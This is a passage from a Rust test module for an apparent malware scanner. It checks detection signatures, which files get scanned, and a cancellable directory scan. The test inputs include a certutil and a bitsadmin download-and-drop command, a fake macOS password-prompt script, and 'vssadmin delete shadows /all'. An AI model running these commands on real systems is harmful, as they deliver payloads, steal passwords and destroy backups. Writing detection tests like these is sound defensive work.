        assert!(script_signature(Path::new("/Users/a/go/pkg/mod/x@v1/_scripts/t.ps1"), t).is_none());
        assert_eq!(script_signature(Path::new("/Users/a/Downloads/t.ps1"), t).unwrap().0, "Trojan.DefenseEvasion.AvTamper");
    }

    #[test]
    fn lolbin_downloaders() {
        let s = script_signature(Path::new("/d/a.bat"), b"certutil -urlcache -split -f http://x/a.exe %TEMP%\\a.exe").unwrap();
        assert_eq!(s.0, "Trojan.Downloader.LOLBin");
        assert!(script_signature(Path::new("/d/b.cmd"), b"bitsadmin /transfer j http://x/a.exe c:\\a.exe").is_some());
        // 计算校验和等正常用途不报
        assert!(script_signature(Path::new("/d/c.bat"), b"certutil -hashfile setup.exe SHA256").is_none());
        assert!(script_signature(Path::new("/d/d.bat"), b"msiexec /i C:\\setup\\app.msi /qn").is_none());
    }

    #[test]
    fn macos_fake_password_prompt() {
        let sh = b"#!/bin/bash\nosascript -e 'display dialog \"macOS needs your password\" default answer \"\" with hidden answer'\ndscl . authonly \"$USER\" \"$p\"\n";
        assert_eq!(script_signature(Path::new("/d/install.command"), sh).unwrap().0, "Trojan.Stealer.macOS.FakePrompt");
        // 只弹对话框、不验证密码 / 读钥匙串：不报
        let ok = b"#!/bin/bash\nosascript -e 'display dialog \"Name?\" default answer \"\" with hidden answer'\n";
        assert!(script_signature(Path::new("/d/ask.sh"), ok).is_none());
    }

    #[test]
    fn documents_and_media_are_not_read() {
        assert!(!is_candidate(Path::new("/d/photo.jpg"), 20_000_000));
        assert!(!is_candidate(Path::new("/d/report.docx"), 300_000));
        assert!(!is_candidate(Path::new("/d/movie.mp4"), 900_000_000));
        assert!(is_candidate(Path::new("/d/x.exe"), 3_000_000));
        assert!(is_candidate(Path::new("/d/tiny.txt"), 68));
        // 压缩包与能带宏的 Office 文档要解开检查
        assert!(is_candidate(Path::new("/d/invoice.zip"), 300_000));
        assert!(is_candidate(Path::new("/d/通知.docm"), 300_000));
        assert!(is_candidate(Path::new("/d/报表.xls"), 300_000));
        assert!(!is_candidate(Path::new("/d/big.zip"), 500_000_000));
    }

    #[test]
    fn custom_scan_walks_tree_reports_progress_and_can_cancel() {
        let d = tmp("walk");
        std::fs::create_dir_all(d.join("a/b")).unwrap();
        std::fs::write(d.join("a/b/eicar.com"), eicar()).unwrap();
        std::fs::write(d.join("a/readme.md"), "# hello\n".repeat(1000)).unwrap();
        std::fs::write(d.join("a/b/run.bat"), "vssadmin delete shadows /all").unwrap();
        let p = Progress::new();
        let r = scan(&ScanMode::Custom(vec![d.clone()]), &VirusDb::default(), &HashSet::new(), &p);
        assert_eq!(r.scanned, 3);
        assert_eq!(r.detections.len(), 2);
        assert!(p.done.load(Ordering::Relaxed));
        assert_eq!(p.found.load(Ordering::Relaxed), 2);
        let p2 = Progress::new();
        p2.cancel.store(true, Ordering::Relaxed);
        let r2 = scan(&ScanMode::Custom(vec![d.clone()]), &VirusDb::default(), &HashSet::new(), &p2);
        assert!(r2.cancelled && r2.detections.is_empty());
        let _ = std::fs::remove_dir_all(&d);
    }
}
